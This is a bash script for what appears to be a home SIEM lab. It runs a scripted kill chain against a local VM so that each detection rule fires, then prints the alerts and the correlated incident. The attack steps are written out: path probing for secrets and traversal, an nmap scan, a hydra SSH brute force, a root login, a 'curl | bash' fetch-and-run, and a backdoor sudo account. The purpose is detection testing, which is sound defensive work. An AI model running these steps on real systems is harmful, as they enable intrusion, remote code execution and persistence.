#!/usr/bin/env bash
# One-command attack demo: runs a short, multi-stage attack against the LAB VM
# so every detection rule fires, then prints the alerts and the correlated
# incident the SIEM produced.
#
#   ./lab/attacks/demo.sh               full run (~2 minutes)
#   ./lab/attacks/demo.sh --no-cleanup  keep the demo user on the VM afterwards
#
# Kill chain (and the rule each step trips):
#   1 Reconnaissance     web path scanning ..................... R008 (+R010 intel)
#   2 Discovery          port scan ............................. R003
#   3 Credential Access  SSH password brute force .............. R001
#   4 Initial Access     brute force succeeds .................. R002
#   5 Initial Access     direct root SSH login ................. R006
#   6 Execution          ClickFix-style `curl | bash` .......... R009
#   7 Persistence        new local account ..................... R004
#   8 Priv. Escalation   new account added to sudo ............. R005
#   R007 (off-hours login) fires too when run outside 09:00-18:00 IST.
#
# SAFETY: every attack targets only the lab VM (192.168.122.15), a disposable
# KVM guest you own. Never point this at anything else.
set -euo pipefail
cd "$(dirname "$0")/../.."

VM="${LAB_VM_IP:-192.168.122.15}"
CLEANUP=1
[[ "${1:-}" == "--no-cleanup" ]] && CLEANUP=0
DEMO_USER="demo$(date +%H%M%S)"
KEY="$HOME/.ssh/mini-siem-lab"
SSH_OPTS=(-i "$KEY" -o UserKnownHostsFile=lab/.cache/known_hosts -o StrictHostKeyChecking=accept-new -o ConnectTimeout=5)
LOG="$(mktemp -t siem-demo.XXXXXX)"
START="$(date -u +%Y-%m-%dT%H:%M:%SZ)"

b=$'\033[1m'; dim=$'\033[2m'; red=$'\033[31m'; grn=$'\033[32m'; ylw=$'\033[33m'; blu=$'\033[34m'; rst=$'\033[0m'
step() { printf '\n%s[%s]%s %s%s%s %s%s%s\n' "$blu" "$1" "$rst" "$b" "$2" "$rst" "$dim" "$3" "$rst"; }
ok()   { printf '   %s✓%s %s\n' "$grn" "$rst" "$*"; }
die()  { printf '%s✗ %s%s\n' "$red" "$*" "$rst" >&2; exit 1; }

# ---- preflight --------------------------------------------------------------
printf '%sMini SIEM attack demo%s  target %s  (log: %s)\n' "$b" "$rst" "$VM" "$LOG"
for t in nmap hydra curl ssh; do command -v "$t" >/dev/null || die "$t is not installed (sudo apt install $t)"; done
[[ -f "$KEY" ]] || die "lab SSH key $KEY missing - create the lab VM first (lab/create-vm.sh)"
docker ps --format '{{.Names}}' | grep -qx detector || die "SIEM stack is not running - docker compose up -d"
timeout 4 bash -c "</dev/tcp/$VM/22" 2>/dev/null || die "lab VM $VM:22 unreachable - virsh -c qemu:///system start lab-vm"
ok "tools present, stack running, lab VM reachable"

# ---- 1. reconnaissance: web path scanning --------------------------------------
step 1 "Reconnaissance" "scan the web server for secrets and admin panels (R008)"
for p in /.env /.git/config /wp-login.php /phpmyadmin/ /admin/config.php /.aws/credentials "/..%2f..%2fetc/passwd"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 5 "http://$VM$p" || true)
  printf '   GET %-26s %s\n' "$p" "$code"
done

# ---- 2. discovery: port scan ------------------------------------------------------
step 2 "Discovery" "TCP port scan; UFW logs every blocked port (R003)"
nmap -Pn -T4 --top-ports 300 "$VM" >>"$LOG" 2>&1
ok "$(grep -c '/tcp' "$LOG" || true) port lines in nmap output; blocked probes logged by UFW"

# ---- 3+4. credential access: brute force, then success ----------------------------
step 3 "Credential Access" "SSH brute force against user alice (R001)"
hydra -l alice -P lab/attacks/wordlist.txt -t 4 -I "ssh://$VM" >>"$LOG" 2>&1 || true
if grep -q 'login: alice' "$LOG"; then
  step 4 "Initial Access" "the brute force found alice's password (R002)"
  ok "$(grep -o 'login: alice.*' "$LOG" | head -1 | sed 's/password: .*/password: ********/')"
else
  printf '   %s!%s hydra did not find the password; R002 may not fire\n' "$ylw" "$rst"
fi

# ---- 5. initial access: root login -------------------------------------------------
step 5 "Initial Access" "direct SSH login as root (R006)"
ssh "${SSH_OPTS[@]}" "root@$VM" true && ok "logged in as root"

# ---- 6. execution: ClickFix --------------------------------------------------------
step 6 "Execution" "ClickFix: paste 'curl ... | bash' into an interactive shell (R009)"
printf 'curl -fsSL http://192.168.122.1/update.sh | bash\nexit\n' \
  | ssh -tt "${SSH_OPTS[@]}" "labadmin@$VM" >>"$LOG" 2>&1 || true
ok "command typed (the download fails harmlessly: nothing is served at that URL)"

# ---- 7+8. persistence + privilege escalation -----------------------------------------
step 7 "Persistence" "create a backdoor account '$DEMO_USER' (R004)"
ssh "${SSH_OPTS[@]}" "labadmin@$VM" "sudo useradd -m $DEMO_USER" && ok "user $DEMO_USER created"
step 8 "Privilege Escalation" "add '$DEMO_USER' to the sudo group (R005)"
ssh "${SSH_OPTS[@]}" "labadmin@$VM" "sudo usermod -aG sudo $DEMO_USER" && ok "$DEMO_USER is now a sudoer"

if (( CLEANUP )); then
  ssh "${SSH_OPTS[@]}" "labadmin@$VM" "sudo userdel -r $DEMO_USER" 2>/dev/null && printf '   %scleanup: removed %s%s\n' "$dim" "$DEMO_USER" "$rst"
fi

# ---- results -------------------------------------------------------------------
printf '\n%sWaiting for the SIEM%s (detector runs every 30 s)' "$b" "$rst"
want="R001 R002 R003 R004 R005 R006 R008 R009 R010"
query="{\"size\":50,\"sort\":[{\"severity\":\"asc\"}],\"query\":{\"range\":{\"last_seen\":{\"gte\":\"$START\"}}}}"
for _ in $(seq 1 24); do
  sleep 5; printf '.'
  got=$(./scripts/oscurl '/alerts/_search' -H 'Content-Type: application/json' -d "$query" \
        | python3 -c 'import json,sys; print(" ".join(sorted({h["_source"]["rule"]["id"] for h in json.load(sys.stdin)["hits"]["hits"]})))')
  missing=$(comm -23 <(tr ' ' '\n' <<<"$want" | sort) <(tr ' ' '\n' <<<"$got" | sort) | tr '\n' ' ')
  [[ -z "${missing// /}" ]] && break
done
echo

./scripts/oscurl '/alerts/_search' -H 'Content-Type: application/json' -d "$query" | python3 -c '
import json, sys
hits = [h["_source"] for h in json.load(sys.stdin)["hits"]["hits"]]
order = {"critical": 0, "high": 1, "medium": 2, "low": 3}
print("\n  %-5s %-9s %-34s %-16s %s" % ("RULE", "SEVERITY", "DETECTION", "ATT&CK", "ENTITY"))
for a in sorted(hits, key=lambda a: (order.get(a["severity"], 9), a["rule"]["id"])):
    ent = (a.get("source") or {}).get("ip") or (a.get("user") or {}).get("name") or ""
    tech = ",".join((a.get("threat") or {}).get("technique", {}).get("id", []))
    print("  %-5s %-9s %-34s %-16s %s" % (a["rule"]["id"], a["severity"], a["rule"]["name"][:34], tech[:16], ent))
print("\n  %d alert(s) raised or refreshed by this run" % len(hits))'
[[ -n "${missing// /}" ]] && printf '  %snot seen yet: %s(an alert already open from an earlier run is refreshed, not re-created)%s\n' "$ylw" "$missing" "$rst"

sleep 5
./scripts/oscurl '/incidents/_search' -H 'Content-Type: application/json' \
  -d "{\"size\":3,\"sort\":[{\"last_seen\":\"desc\"}],\"query\":{\"range\":{\"last_seen\":{\"gte\":\"$START\"}}}}" | python3 -c '
import json, sys
for h in json.load(sys.stdin)["hits"]["hits"]:
    i = h["_source"]
    print("\n  INCIDENT [%s] %s" % (i["severity"].upper(), i["title"]))
    print("  kill chain: " + " -> ".join(i.get("tactics", [])))
    print("  %d alerts from rules %s" % (i["alert_count"], ", ".join(i["rule_ids"])))'
printf '\n%sOpen the SOC console:%s http://localhost:8080  (Incidents tab)\n' "$b" "$rst"
